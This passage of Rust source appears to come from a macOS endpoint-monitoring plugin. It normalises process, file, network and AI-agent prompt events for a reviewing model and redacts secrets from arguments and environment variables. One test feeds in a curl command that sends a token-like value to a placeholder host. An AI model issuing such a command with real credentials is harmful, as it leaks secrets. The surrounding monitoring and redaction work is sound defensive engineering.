    let window = time.and_then(five_minutes).unwrap_or_default();
    let of = format!("{}:{start}:{window}:{did}", actor.pid);
    let first = |file: &str| {
        let key = format!("u:{of}:{file}");
        let new = !matches!(state::get(&key), Ok(Some(_)));
        if new {
            let _ = state::set(&key, &Scalar::Str(String::new()), Some(UNLISTED_TTL_MS));
        }
        new
    };
    let Some(own) = own else {
        return first(file).then(|| file.to_string());
    };
    // past [`NAMED`] files of one folder, the folder: a tool unpacking a
    // package, or a search, whatever its folder is called
    let count = format!("c:{of}:{own}");
    let named = match state::get(&count) {
        Ok(Some(Scalar::Int(n))) => n,
        _ => 0,
    };
    if named >= NAMED {
        return first(own).then(|| own.to_string());
    }
    if !first(file) {
        return None;
    }
    let _ = state::set(&count, &Scalar::Int(named + 1), Some(UNLISTED_TTL_MS));
    Some(file.to_string())
}

/// How many files of one folder that no list names, or of the owner's
/// messages, notes or mail, are kept by name, for a process and a window. Any
/// other listed file is kept however many came before it.
const NAMED: i64 = 12;

const UNLISTED: &str = "a change to a hidden file or a Library file, where programs keep settings and keys, that no list names: kept for where it is";

/// Longer than a window, by which a file kept once is known.
const UNLISTED_TTL_MS: u64 = 600_000;

/// The path a `create` or `rename` wrote to: an existing file, or a new name
/// in a directory.
fn destination(body: &Value) -> Option<String> {
    if let Some(p) = str_at(body, "/destination/existing_file/path") {
        return Some(p.to_string());
    }
    let dir = str_at(body, "/destination/new_path/dir/path")?;
    let name = str_at(body, "/destination/new_path/filename")?;
    Some(format!("{}/{name}", dir.trim_end_matches('/')))
}

/// An OTLP headers value (`Authorization=Bearer …,x-team=acme`) with each
/// header's value taken out: which headers telemetry carries says where it
/// goes, and their values are its keys.
fn header_names(v: &str) -> String {
    v.split(',')
        .map(|h| match h.split_once('=') {
            Some((name, _)) => format!("{}=…", name.trim()),
            None => "…".to_string(),
        })
        .collect::<Vec<_>>()
        .join(",")
}

/// `K=V` entries to the kept names, and how many there were.
fn environment(env: Option<&Value>) -> (Map<String, Value>, usize) {
    let mut kept = Map::new();
    let Some(entries) = env.and_then(Value::as_array) else {
        return (kept, 0);
    };
    for e in entries.iter().filter_map(Value::as_str) {
        let Some((k, v)) = e.split_once('=') else {
            continue;
        };
        if ENV_KEEP.contains(&k) || otel_matters(k) {
            let v = if k.ends_with("_HEADERS") {
                header_names(v)
            } else if k.to_ascii_lowercase().ends_with("_proxy")
                || k.ends_with("_INDEX_URL")
                || k.to_ascii_lowercase().ends_with("_registry")
            {
                without_userinfo(v)
            } else {
                v.to_string()
            };
            kept.insert(k.to_string(), json!(v));
        }
    }
    (kept, entries.len())
}

/// The names of the variables in `K=V` entries that hold a secret
/// ([`secrets::in_variable`]), sorted and each once. Never a value: what
/// a record says is that the program was started holding it.
fn secret_names(env: Option<&Value>) -> Vec<String> {
    let entries = env.and_then(Value::as_array);
    let names: std::collections::BTreeSet<&str> = entries
        .into_iter()
        .flatten()
        .filter_map(|e| e.as_str()?.split_once('='))
        .filter(|(k, v)| secrets::in_variable(k, v))
        .map(|(k, _)| k)
        .collect();
    names.into_iter().map(str::to_string).collect()
}

/// A record's place in the tree: the programs above `pid` (`parents`, with
/// their arguments, and `lineage`, without), each ending where the chain
/// does, and its `session`. launchd itself has none.
fn situate(out: &mut Map<String, Value>, pid: i64, ppid: i64, rec: &Map<String, Value>) {
    if pid > 1 {
        // when its parent started, if the tree has the process under it
        let started = known(pid).filter(|k| k.ppid == ppid).and_then(|k| k.pstart);
        let (above, end) = parents(ppid, started);
        let mut shown: Vec<String> = above
            .iter()
            .map(|k| match &k.command {
                Some(c) => format!("{} {c}", k.who()),
                None => k.who().to_string(),
            })
            .collect();
        shown.push(end.to_string());
        out.insert("parents".into(), json!(shown));
        // who each is without its arguments, for the summary to tell the same
        // program run by the person from one run by a package's script
        let mut lineage: Vec<&str> = above.iter().map(Known::who).collect();
        lineage.push(end);
        out.insert("lineage".into(), json!(lineage));
    }
    let (sid, who) = entry(pid);
    let mut session = json!({"id": sid.to_string(), "entry": who});
    // an agent's session is cut at the person's prompts and then into
    // pieces of its turn, any other by the clock
    let time = rec.get("time").and_then(Value::as_str);
    match turn(sid) {
        Some(t) => {
            session["window"] = json!(piece(&t, time));
            session["turn"] = json!(t);
        }
        None => {
            if let Some(w) = time.and_then(window) {
                session["window"] = json!(w);
            }
        }
    }
    // the job this is a run of: the pid is this run's, the job every run's
    if let Some(job) = known(pid).and_then(|k| k.job) {
        session["job"] = json!(job);
    }
    out.insert("session".into(), session);
}

/// A turn is summarized and judged this many seconds of its events at a
/// time: a long turn whole was fifty kilobytes with half its programs left
/// out, and its verdict came when it ended. As short as [`window`], so that
/// most of what a turn runs has been judged before it does anything that
/// waits for a verdict. What it costs is more verdicts, each a chance to
/// flag what the last had passed.
const PIECE_SECS: i64 = 30;

/// Seconds since 1970 of an RFC 3339 time in UTC, to the second.
fn secs(t: &str) -> Option<i64> {
    let n = |r: std::ops::Range<usize>| t.get(r)?.parse::<i64>().ok();
    let (y, m, d) = (n(0..4)?, n(5..7)?, n(8..10)?);
    // days from the civil date (Howard Hinnant's algorithm)
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y - era * 400;
    let doy = (153 * (if m > 2 { m - 3 } else { m + 9 }) + 2) / 5 + d - 1;
    let days = era * 146_097 + yoe * 365 + yoe / 4 - yoe / 100 + doy - 719_468;
    Some(days * 86_400 + n(11..13)? * 3600 + n(14..16)? * 60 + n(17..19)?)
}

/// The piece of the turn begun at `turn` that an event at `time` is in:
/// `<turn>+<n>`, by the event's own time, so a replay cuts as a live run does.
fn piece(turn: &str, time: Option<&str>) -> String {
    let n = time
        .and_then(secs)
        .zip(secs(turn))
        .map_or(0, |(at, began)| (at - began).max(0) / PIECE_SECS);
    format!("{turn}+{n:03}")
}

/// A session's turn lasts this long after its prompt, unless another comes:
/// what an agent runs for an hour was asked for once; what its program does
/// the next day was not.
const TURN_TTL_MS: u64 = 7_200_000;

/// The window of a session a person has prompted an agent in: the time of
/// their latest prompt, to the second. Records are summarized a window at a
/// time, so a prompt and everything the agent did until the next are one
/// summary (or several in a row, when it runs long), never a prompt in one
/// and the commands it caused in the next.
fn turn(sid: i64) -> Option<String> {
    match state::get(&format!("turn:{sid}")) {
        Ok(Some(Scalar::Str(t))) => Some(t),
        _ => None,
    }
}

/// A connection from the source (tcpdump's process-tagged packets): the
/// program that opened it as the tree knows it, else as tcpdump names it, in
/// its session like any event. A connection a system daemon made for an app
/// is the app's (`epid`), with the daemon as `via`.
fn connection(rec: &Map<String, Value>) -> Option<(Map<String, Value>, Norm)> {
    let c = rec.get("net")?;
    let tagged = |k: &str| c.get(k).and_then(Value::as_str).map(str::to_string);
    let pid = int_at(c, "/epid").or_else(|| int_at(c, "/pid"))?;
    if monitored(pid, now_of(rec)) {
        return None;
    }
    let named = tagged("eproc").or_else(|| tagged("proc"));
    let k = known(pid);
    let mut p = Map::new();
    p.insert("pid".into(), json!(pid));
    let ppid = k.as_ref().map_or(0, |k| k.ppid);
    match &k {
        Some(k) => {
            p.insert("ppid".into(), json!(k.ppid));
            p.insert("path".into(), json!(k.path));
            put(&mut p, "name", k.name.clone());
            put(&mut p, "script_sha256", k.script.clone());
            put(&mut p, "command", k.command.clone());
            put(&mut p, "signer", k.signer.clone());
            put(&mut p, "team", k.team.clone());
            if k.seen {
                p.insert("platform".into(), json!(k.platform));
            }
        }
        // a process older than the log: tcpdump's name for it
        None => put(&mut p, "name", named.clone()),
    }
    let mut out = Map::new();
    out.insert("event".into(), json!("connect"));
    out.insert("process".into(), Value::Object(p));
    situate(&mut out, pid, ppid, rec);
    if out["session"]["entry"] == "" {
        out["session"]["entry"] = json!(named.clone().unwrap_or_default());
    }
    let mut x = Map::new();
    for f in ["proto", "dst", "port", "host", "named_by"] {
        if let Some(v) = c.get(f) {
            x.insert(f.into(), v.clone());
        }
    }
    if c.get("epid").is_some() {
        put(&mut x, "via", tagged("proc"));
    }
    out.insert("connect".into(), Value::Object(x));
    let target = tagged("host").or_else(|| tagged("dst"));
    let mut n = Norm {
        actor: Some(k.map(|k| k.ident).or(named).unwrap_or_default()),
        kind: Some("connect".into()),
        principal: Some("none"),
        target,
        ..Norm::default()
    };
    // whose network the address is in, from the enrichment tables
    // (`_facts.ips`): a host name says what was asked for, not who answers
    if let Some(dst) = tagged("dst") {
        n.address("connect.dst", dst);
    }
    Some((out, n))
}

/// The state key the capture's own pid is kept under.
const MONITOR: &str = "monitor";

/// A line from the `macos` source, `{"monitor": {"pid": N}}`: tangent names
/// its own pid as it starts the sensor, and what it and everything under it
/// does (the sensor, tcpdump, the snapshot's `ps`) is left out from here on.
/// A packet capture piped to a socket is what a sniffer looks like, so the
/// judge flagged the capture itself in every run; a name or a command line
/// could not exempt it, since a look-alike is worth a flag.
///
/// The source builds every line it sends, so no program on the Mac can
/// write this one. The declaration is a record of the lake, with the
/// process and its parents, and of no session: in its session the judge
/// read tangent saying its own activity is left out as a program hiding
/// itself, and flagged each start of tangent. A config that feeds this
/// plugin from another source, a socket, lets whatever writes to that
/// source write this line too. One that names a pid the tree does not know
/// is not taken: it would be an exemption with no record of it, for
/// whatever takes the pid next. The latest declaration stands.
fn monitor(rec: &Map<String, Value>) -> Option<(Map<String, Value>, Norm)> {
    let pid = int_at(rec.get("monitor")?, "/pid").filter(|p| *p > 1)?;
    let k = known(pid)?;
    declare(pid, now_of(rec));
    let mut proc = Map::new();
    proc.insert("pid".into(), json!(pid));
    proc.insert("ppid".into(), json!(k.ppid));
    proc.insert("path".into(), json!(k.path));
    put(&mut proc, "name", k.name.clone());
    let mut out = Map::new();
    out.insert("event".into(), json!("monitor"));
    out.insert("process".into(), Value::Object(proc));
    situate(&mut out, pid, k.ppid, rec);
    // the lake's, not a session's: no summary has it, and no judge reads it
    out.remove("session");
    out.insert(
        "detail".into(),
        json!({"declared": "this process says it is the capture: what it and the programs under it do is left out of the records from here on"}),
    );
    let n = Norm {
        actor: Some(k.ident),
        kind: Some("monitor".into()),
        principal: Some("none"),
        ..Norm::default()
    };
    Some((out, n))
}

/// The capture's pid, and when that was written, kept as long as a row of
/// the tree.
fn declare(pid: i64, now: Option<i64>) {
    let _ = state::set(
        MONITOR,
        &Scalar::Str(format!("{pid}\t{}", now.unwrap_or(0))),
        Some(PROC_TTL_MS),
    );
}

/// Whether `pid` is the capture's own process or one under it. The
/// declaration is made once, at the capture's start, so it is written again
/// while the capture is seen at work ([`REFRESH_SECS`]).
fn monitored(mut pid: i64, now: Option<i64>) -> bool {
    let Ok(Some(Scalar::Str(m))) = state::get(MONITOR) else {
        return false;
    };
    let (m, written) = m.split_once('\t').unwrap_or((&m, ""));
    let Ok(m) = m.parse::<i64>() else {
        return false;
    };
    let written = written.parse::<i64>().unwrap_or(0);
    for _ in 0..PARENTS {
        if pid == m {
            if now.is_some_and(|now| now - written >= REFRESH_SECS) {
                declare(m, now);
            }
            return true;
        }
        match known(pid) {
            Some(k) if k.ppid > 1 => pid = k.ppid,
            _ => return false,
        }
    }
    false
}

/// A prompt kept to this many bytes: enough to say what was asked; a pasted
/// file is not the request.
const PROMPT_BYTES: usize = 4000;

/// A prompt from the source: what a person asked an AI coding agent,
/// as the agent's transcript records it. Endpoint Security shows what the
/// agent then ran and never why, so the prompt is a record in the session
/// the agent is in: `pids` names the agent's process, and the first of them
/// the tree knows places it. A prompt with no pid the tree knows (a session
/// no running agent holds) belongs to no session and is dropped.
fn prompt(rec: &Map<String, Value>) -> Option<(Map<String, Value>, Norm)> {
    let p = rec.get("prompt")?;
    let text = str_at(p, "/text").filter(|t| !t.trim().is_empty())?;
    let (pid, k) = p
        .get("pids")?
        .as_array()?
        .iter()
        .filter_map(Value::as_i64)
        .find_map(|pid| known(pid).map(|k| (pid, k)))?;
    let mut proc = Map::new();
    proc.insert("pid".into(), json!(pid));
    proc.insert("ppid".into(), json!(k.ppid));
    proc.insert("path".into(), json!(k.path));
    put(&mut proc, "name", k.name.clone());
    let mut out = Map::new();
    out.insert("event".into(), json!("prompt"));
    out.insert("process".into(), Value::Object(proc));
    situate(&mut out, pid, k.ppid, rec);
    // a prompt opens its session's next turn, and is the first record of it;
    // one typed while the agent worked adds to the turn under way
    let during = p["during"] == true;
    if during {
        // nothing to open
    } else if let (Some(at), Some(sid)) = (
        rec.get("time")
            .and_then(Value::as_str)
            .and_then(|t| t.get(..19)),
        out["session"]["id"].as_str().map(str::to_string),
    ) {
        let _ = state::set(
            &format!("turn:{sid}"),
            &Scalar::Str(at.to_string()),
            Some(TURN_TTL_MS),
        );
        out["session"]["window"] = json!(piece(at, Some(at)));
        out["session"]["turn"] = json!(at);
    }
    let mut end = text.len().min(PROMPT_BYTES);
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    let mut x = Map::new();
    x.insert("text".into(), json!(&text[..end]));
    // `after`: what the agent last said before the prompt, its start and end
    for f in ["agent", "session", "cwd", "after"] {
        if let Some(v) = p.get(f).filter(|v| v.is_string()) {
            x.insert(f.into(), v.clone());
        }
    }
    if during {
        x.insert("during".into(), json!(true));
    }
    // sent by whatever started the agent (`claude -p`), not typed into it
    if p["headless"] == true {
        x.insert("headless".into(), json!(true));
    }
    out.insert("prompt".into(), Value::Object(x));
    let n = Norm {
        actor: Some(k.ident),
        kind: Some("prompt".into()),
        principal: Some("none"),
        ..Norm::default()
    };
    Some((out, n))
}

/// The record as a model reads it, and its `_norm`; None for an event that
/// is nobody's business.
fn finished(rec: &Map<String, Value>) -> Option<(Map<String, Value>, Norm)> {
    let event = rec.get("event")?.as_object()?;
    let (kind, body) = event.iter().next()?;
    let actor = proc_of(rec.get("process")?)?;

    // the tree first, whatever becomes of the event; a row that is of an
    // earlier process with this pid is as good as none
    let now = now_of(rec);
    let mine = known(actor.pid).filter(|k| !k.other(actor.start.as_deref()));
    // first seen: its parent is whoever has the parent's pid now
    let parent_started = |ppid: i64| known(ppid).and_then(|p| p.start).filter(|_| ppid > 1);
    match &mine {
        None => {
            let mut a = actor.clone();
            a.pstart = parent_started(a.ppid);
            remember(&a, None, now);
        }
        // known from a snapshot: now by its signature too, under the parent
        // the snapshot saw if launchd has taken it since
        Some(k) if !k.seen => {
            let mut a = actor.clone();
            if a.ppid <= 1 && k.ppid > 1 {
                a.ppid = k.ppid;
            }
            a.pstart = parent_started(a.ppid);
            // what the snapshot said it was started to do
            a.name = k.name.clone();
            a.command = k.command.clone();
            remember(&a, None, now);
        }
        Some(k) => {
            // launchd has taken it: what started it has exited, and is kept
            // for as long as this is at work
            if actor.ppid <= 1 && k.ppid > 1 {
                if let Some(p) = known(k.ppid).filter(|p| !p.other(k.pstart.as_deref())) {
                    hold(k.ppid, &p);
                }
            }
            keep(actor.pid, k, now);
        }
    }
    match kind.as_str() {
        "fork" => {
            if let Some(mut child) = proc_of(&body["child"]) {
                if let Some(k) = &mine {
                    child.name = k.name.clone();
                    child.script = k.script.clone();
                    child.command = k.command.clone();
                }
                child.pstart = actor.start.clone();
                let e = inherited(&actor, &child);
                // a job's run is its session: what a login or sshd under it
                // starts is a session of its own, and no part of the job
                if e.0 != child.pid {
                    child.job = mine.as_ref().and_then(|k| k.job.clone());
                }
                remember(&child, Some(&e), now);
            }
            return None;
        }
        "exit" => {
            if let Some(k) = mine {
                let mut gone = actor;
                gone.ppid = k.ppid;
                gone.name = k.name;
                gone.script = k.script;
                gone.command = k.command;
                gone.pstart = k.pstart;
                gone.job = k.job;
                store(&gone, k.entry.as_ref(), None, EXITED_TTL_MS);
            }
            return None;
        }
        _ => {}
    }
    // the parent the tree saw it forked from: when that exits, launchd
    // takes the child, and the event's ppid says 1
    let first_ppid = |live: i64| match &mine {
        Some(k) if live <= 1 && k.ppid > 1 => k.ppid,
        _ => live,
    };

    // An exec's arguments, with the secrets given on them taken out before
    // anything is built from them: the record, and the name its children
    // carry as their parent.
    let args: Vec<String> = body
        .get("args")
        .and_then(Value::as_array)
        .map(|a| {
            let said: Vec<String> = a
                .iter()
                .map(|x| x.as_str().map_or_else(|| x.to_string(), str::to_string))
                .collect();
            // the program's own arguments: a password among them goes too
            secrets::argv(&said)
        })
        .unwrap_or_default();

    // An exec's process is the program that started, under the pid it took
    // over; the one that launched it is the first of its parents.
    let actor = match kind.as_str() {
        "exec" => {
            let mut target = proc_of(&body["target"])?;
            let args: Vec<&str> = args.iter().map(String::as_str).collect();
            let named = match (str_at(body, "/script/path"), interpreter(&target.path)) {
                // a `#!` file: its arguments follow it
                (Some(s), Some(i)) => {
                    let base = s.rsplit('/').next().unwrap_or(s);
                    let at = args
                        .iter()
                        .skip(1)
                        .position(|a| a.rsplit('/').next() == Some(base))
                        .map_or(1, |p| p + 2);
                    let shown = home(s).map(|(_, t)| t).unwrap_or(s.to_string());
                    Some((format!("{i} {shown}"), at, Some(s.to_string())))
                }
                _ => script_at(&target.path, &args, str_at(body, "/cwd/path")),
            };
            let from = named.as_ref().map_or(1, |(_, at, _)| *at);
            // the script's hash, where the sensor read the file it names
            target.script = named
                .as_ref()
                .and_then(|(_, _, file)| file.as_deref())
                .and_then(|file| body.get("hashes")?.get(file)?.as_str())
                .filter(|h| h.len() == 64 && h.bytes().all(|b| b.is_ascii_hexdigit()))
                .map(str::to_string);
            target.name = named.map(|(n, _, _)| n);
            target.command = command(&args, from);
            target.ppid = first_ppid(target.ppid);
            target.pstart = mine.as_ref().and_then(|k| k.pstart.clone());
            target.job = mine
                .as_ref()
                .and_then(|k| run_of(k, target.uid).or_else(|| k.job.clone()));
            // an exec keeps the process's session; an entry point that execs
            // (login's shell, a shell's `exec`) takes its new name
            let e = mine.and_then(|k| k.entry).map(|(pid, who)| {
                if pid == target.pid {
                    (pid, target.ident())
                } else {
                    (pid, who)
                }
            });
            remember(&target, e.as_ref(), now);
            target
        }
        _ => {
            let mut a = actor;
            a.ppid = first_ppid(a.ppid);
            // as the tree has it: from its exec, or from a snapshot, whose
            // path is `ps`'s and may be written another way
            let k = mine.filter(|k| k.path == a.path || !k.seen);
            a.name = k.as_ref().and_then(|k| k.name.clone());
            a.script = k.as_ref().and_then(|k| k.script.clone());
            a.command = k.and_then(|k| k.command);
            a
        }
    };

    // the capture's own programs: the tree knows them, the record does not
    if monitored(actor.pid, now) {
        return None;
    }

    let mut out = Map::new();
    out.insert("event".into(), json!(kind));
    let mut process = actor.json();
    // what it was started to do, on a record that is not its start: the
    // exec holds the whole command line, and a summary without the exec
    // (a later window, a process older than the log) has this of it
    if kind != "exec" {
        if let (Some(command), Some(p)) = (&actor.command, process.as_object_mut()) {
            p.insert("command".into(), json!(command));
        }
    }
    out.insert("process".into(), process);
    situate(&mut out, actor.pid, actor.ppid, rec);
    // whose behalf it works on, by name: `process.responsible` is a pid
    if let Some(r) = actor.responsible {
        let who = match known(r) {
            Some(k) => k.who().to_string(),
            None if r == 1 => LAUNCHD.to_string(),
            None => UNSEEN.to_string(),
        };
        out.insert("responsible".into(), json!(who));
    }

    let mut n = Norm {
        actor: Some(job(&actor)),
        kind: Some(kind.clone()),
        principal: Some("none"), // a program, not a person the profile could know
        ..Norm::default()
    };
    let mut org = home(&actor.path).map(|(name, _)| name.to_string());

    // what the event touched, and whether that is worth a model's time
    let mut touched: Option<(String, Option<Group>)> = None;
    let time = rec.get("time").and_then(Value::as_str);
    match kind.as_str() {
        "exec" => {
            let mut x = Map::new();
            if body.get("args").is_some() {
                x.insert("args".into(), cut_args(&json!(args)));
            }
            let cwd = str_at(body, "/cwd/path");
            org = org.or_else(|| cwd.and_then(home).map(|(name, _)| name.to_string()));
            put(&mut x, "cwd", cwd);
            put(&mut x, "script", str_at(body, "/script/path"));
            let (env, count) = environment(body.get("env"));
            x.insert("env_count".into(), json!(count));
            if !env.is_empty() {
                n.fact(
                    "steering_env",
                    "the environment sets code every process loads, where traffic goes, an AI agent's config or telemetry, or names the package script that is running",
                );
                x.insert("env".into(), Value::Object(env));
            }
            let holds = secret_names(body.get("env"));
            if !holds.is_empty() {
                x.insert("secret_env".into(), json!(holds));
            }
            // the program, or the script an interpreter runs
            let script = str_at(body, "/script/path")
                .map(str::to_string)
                .or_else(|| {
                    actor
                        .name
                        .as_deref()
                        .and_then(|n| n.split_once(' '))
                        .map(|(_, p)| p.to_string())
                });
            if scratch(&actor.path) || script.as_deref().is_some_and(scratch) {
                n.fact(
                    "scratch_program",
                    "the program runs from a temporary, cache, download or node_modules directory",
                );
            }
            if actor.signer.is_none() && actor.team.is_none() && !actor.platform {
                n.fact("unsigned", "the program has no code signature");
            }
            out.insert("exec".into(), Value::Object(x));
        }
        "open" => {
            let file = str_at(body, "/file/path")?.to_string();
            let write = int_at(body, "/fflag").unwrap_or(0) & FWRITE != 0;
            let did = if write { "write" } else { "read" };
            touched = Some(match group(&file) {
                Some(g) if !write && !g.read_matters() => return None,
                Some(g) => (file, Some(g)),
                None if !write => return None,
                None => (unlisted(&actor, &file, did, time)?, None),
            });
            out.insert("access".into(), json!(did));
        }
        "close" => {
            if !body["modified"].as_bool().unwrap_or(false) {
                return None;
            }
            let file = str_at(body, "/target/path")?.to_string();
            touched = Some(match group(&file) {
                Some(g) => (file, Some(g)),
                None => (unlisted(&actor, &file, "write", time)?, None),
            });
            out.insert("modified".into(), json!(true));
        }
        // the sensor's own line for a write it held: the lines that changed,
        // and no more of the file
        "edit" => {
            let file = str_at(body, "/target/path")?.to_string();
            let g = group(&file)?;
            let lines = |key: &str| -> Vec<String> {
                let said = body[key].as_array().into_iter().flatten();
                secrets::hidden(
                    &said
                        .filter_map(|l| l.as_str().map(str::to_string))
                        .collect::<Vec<_>>(),
                )
            };
            out.insert(
                "diff".into(),
                json!({ "added": lines("added"), "removed": lines("removed"), "cut": int_at(body, "/cut").unwrap_or(0) }),
            );
            touched = Some((file, Some(g)));
        }
        "create" => {
            let file = destination(body)?;
            touched = Some(match group(&file) {
                Some(g) => (file, Some(g)),
                None => (unlisted(&actor, &file, "write", time)?, None),
            });
        }
        "unlink" => {
            let file = str_at(body, "/target/path")?.to_string();
            touched = Some(match group(&file) {
                Some(g) => (file, Some(g)),
                None => (unlisted(&actor, &file, "unlink", time)?, None),
            });
        }
        "rename" => {
            let from = str_at(body, "/source/path")?.to_string();
            let to = destination(body)?;
            // by either name; and a directory moved takes every file under it to
            // another name, or brings files to names a rule has, with no event
            // on any of them
            let g = group(&to)
                .or_else(|| group(&from))
                .or_else(|| paths::held(&to))
                .or_else(|| paths::held(&from));
            // else for where it is, so what is moved out of a watched place is seen
            let to = match g {
                Some(_) => to,
                None => match unlisted(&actor, &to, "rename", time) {
                    Some(kept) => kept,
                    None if place(&to).is_some() => return None,
                    None => unlisted(&actor, &from, "rename", time).map(|_| to)?,
                },
            };
            if body.pointer("/destination/existing_file").is_some() {
                n.fact(
                    "rename_over",
                    "the file was replaced by renaming another over it",
                );
            }
            out.insert("from".into(), json!(from));
            touched = Some((to, g));
        }
        // a second name for a file, or a copy of it made without reading it: what
        // is then read is the other name, which no rule knows. So it is kept
        // by the file it is of, and the record is of the new name, as a
        // rename's is
        "link" | "clone" => {
            let from = str_at(body, "/source/path")?.to_string();
            let dir = str_at(body, "/target_dir/path")?;
            let name = str_at(body, "/target_filename").or_else(|| str_at(body, "/target_name"))?;
            let to = format!("{}/{name}", dir.trim_end_matches('/'));
            let of = group(&from).or_else(|| paths::held(&from));
            touched = Some(if kind == "clone" {
                // the new file has its own `create`; a copy is a read
                (to, Some(of.filter(|g| g.read_matters())?))
            } else {
                // a write by either name is a write of the file
                match of.or_else(|| group(&to)) {
                    Some(g) => (to, Some(g)),
                    None => (unlisted(&actor, &to, "write", time)?, None),
                }
            });
            out.insert("from".into(), json!(from));
        }
        // rare and each its own story (btm_launch_item_add, tcc_modify, ...): as it came, less the stat blocks
        _ => {
            let mut detail = body.clone();
            if let Value::Object(m) = &mut detail {
                normkit::prune(m, &|k, _| k == "stat");
            }
            out.insert("detail".into(), normkit::shrink(&detail, DETAIL_BYTES));
        }
    }

    // macOS's own services are in the owner's messages, notes and mail all
    // day, and a backup opens every file of them
    if let Some((file, _)) = touched.as_mut() {
        let from = out.get("from").and_then(Value::as_str).map(str::to_string);
        let of = |p: &str| private(p).map(str::to_string);
        let (own, source) = (of(file), from.as_deref().and_then(of));
        if (own.is_some() || source.is_some()) && service(&actor) && actor.path != FINDER {
            return None;
        }
        if let (Some(from), Some(source), "link" | "clone") = (&from, source, kind.as_str()) {
            // a store copied file by file is said by its folder too, and where it went
            let kept = once(&actor, from, Some(&source), kind, time)?;
            if kept != *from {
                file.truncate(file.rfind('/').map_or(0, |at| at + 1));
                out.insert("from".into(), json!(kept));
            }
        } else if let (Some(own), true) = (own, kind != "rename") {
            let did = match out.get("access").and_then(Value::as_str) {
                Some("read") => "read",
                _ if kind == "unlink" => "unlink",
                _ => "write",
            };
            *file = once(&actor, file, Some(&own), did, time)?;
        }
    }
    if let Some((file, g)) = touched {
        match g {
            Some(g) => n.fact(g.key(), g.note()),
            None => n.fact("unlisted", UNLISTED),
        }
        org = org.or_else(|| home(&file).map(|(name, _)| name.to_string()));
        n.target = Some(file.clone());
        out.insert("file".into(), json!(file));
    }
    n.org = org;
    Some((out, n))
}

impl Guest for Component {
    fn metadata() -> Meta {
        Meta {
            name: "macos".to_string(),
            version: "0.1.0".to_string(),
        }
    }

    /// A line from the sensor: an `event` from a `process`; or a connection
    /// tcpdump saw.
    fn probe() -> Vec<Selector> {
        vec![
            Selector {
                any: Vec::new(),
                all: vec![
                    Pred::Has("event".to_string()),
                    Pred::Has("process.audit_token".to_string()),
                ],
                none: Vec::new(),
            },
            Selector {
                any: Vec::new(),
                all: vec![Pred::Has("net.dst".to_string())],
                none: Vec::new(),
            },
            Selector {
                any: Vec::new(),
                all: vec![Pred::Has("ps.pid".to_string())],
                none: Vec::new(),
            },
            Selector {
                any: Vec::new(),
                all: vec![Pred::Has("prompt.text".to_string())],
                none: Vec::new(),
            },
            Selector {
                any: Vec::new(),
                all: vec![Pred::Has("monitor.pid".to_string())],
                none: Vec::new(),
            },
        ]
    }

    fn process_logs(input: Vec<Logview>) -> Result<Vec<u8>, String> {
        let kit = factskit::kit(lookup);
        let mut out = Vec::new();
        for lv in input {
            let read = normkit::record(&lv.log())?;
            let made = if read.contains_key("ps") {
                snapshot(&read);
                None
            } else if read.contains_key("net") {
                connection(&read)
            } else if read.contains_key("prompt") {
                prompt(&read)
            } else if read.contains_key("monitor") {
                monitor(&read)
            } else {
                finished(&read)
            };
            if let Some((rec, n)) = made {
                // the sensor's `time`, and no `source`: the stamp is built, not read
                let mut stamp = Stamp::of(&read);
                if let Some(t) = read.get("time").and_then(Value::as_str) {
                    stamp.ts = t.to_string();
                }
                stamp.source = "macos".into();
                kit.write(&mut out, stamp, rec, n)?;
            }
        }
        Ok(out)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A command line as `ps` lists it: the script an interpreter runs and
    /// what follows it, whatever the process calls itself and whatever
    /// spaces its path holds, with a key taken out.
    #[test]
    fn a_listed_command_line_is_the_script_and_its_arguments() {
        assert_eq!(
            listed("/usr/local/bin/node", "node /srv/app/server.js --port 8080"),
            (
                Some("node /srv/app/server.js".into()),
                Some("--port 8080".into())
            )
        );
        // the path, spaces and all, is not an argument
        assert_eq!(
            listed(
                "/Applications/Visual Studio Code.app/Contents/MacOS/Electron",
                "/Applications/Visual Studio Code.app/Contents/MacOS/Electron --type=renderer"
            ),
            (None, Some("--type=renderer".into()))
        );
        // a login shell, as the source names it and as it names itself
        assert_eq!(listed("zsh", "-zsh"), (None, None));
        let (_, command) = listed(
            "/usr/bin/curl",
            "curl -H ghp_examplesecretvalue0000000000000000 https://x.example",
        );
        assert_eq!(
            command.unwrap(),
            "-H ghp_[secret: 34 bytes] https://x.example"
        );
    }

    fn name(path: &str, args: &[&str], cwd: &str) -> Option<String> {
        script_name(path, args, Some(cwd)).map(|(n, _)| n)
    }

    #[test]
    fn a_turn_is_cut_into_pieces_by_its_events_times() {
        let turn = "2026-11-10T19:01:36";
        let at = |t: &str| piece(turn, Some(t));
        assert_eq!(at("2026-11-10T19:01:36.421Z"), "2026-11-10T19:01:36+000");
        assert_eq!(at("2026-11-10T19:02:05.999Z"), "2026-11-10T19:01:36+000");
        assert_eq!(at("2026-11-10T19:02:06.000Z"), "2026-11-10T19:01:36+001");
        assert_eq!(at("2026-11-10T19:10:46.000Z"), "2026-11-10T19:01:36+018");
        // across midnight, and an event the reader sent a moment early
        assert_eq!(
            piece("2026-11-10T23:59:50", Some("2026-11-11T00:00:25Z")),
            "2026-11-10T23:59:50+001"
        );
        assert_eq!(at("2026-11-10T19:01:35.000Z"), "2026-11-10T19:01:36+000");
        assert_eq!(secs("1970-01-02T00:00:01Z"), Some(86_401));
    }

    #[test]
    fn a_row_reads_back_as_it_was_written() {
        let mut p = proc_of(&json!({
            "audit_token": {"pid": 812},
            "ppid": 700,
            "executable": {"path": "/tmp/a\t\t\tI\t\t\tcom.example.browser\tTEAM123456\t1"},
            "signing_id": "",
            "start_time": "2026-03-02T10:00:00.250000000Z",
        }))
        .unwrap();
        p.name = Some("node ~/x/back\\slash\nline.js".into());
        p.script = Some("ab".repeat(32));
        let k = read_row(&row(&fields_of(&p, Some(&(700, "zsh".into())), Some(5)))).unwrap();
        assert_eq!(k.script, p.script);
        // a tab in a path is part of the path, not a signer after it
        assert_eq!(k.path, p.path);
        assert_eq!((&k.signer, &k.team, k.platform), (&None, &None, false));
        assert_eq!(k.name, p.name);
        assert_eq!(k.entry, Some((700, "zsh".to_string())));
        assert_eq!((k.ppid, k.written), (700, Some(5)));
        // the same pid started at another time is another process
        assert_eq!(k.start.as_deref(), Some("2026-03-02T10:00:00"));
        assert!(!k.other(Some("2026-03-02T10:00:00")));
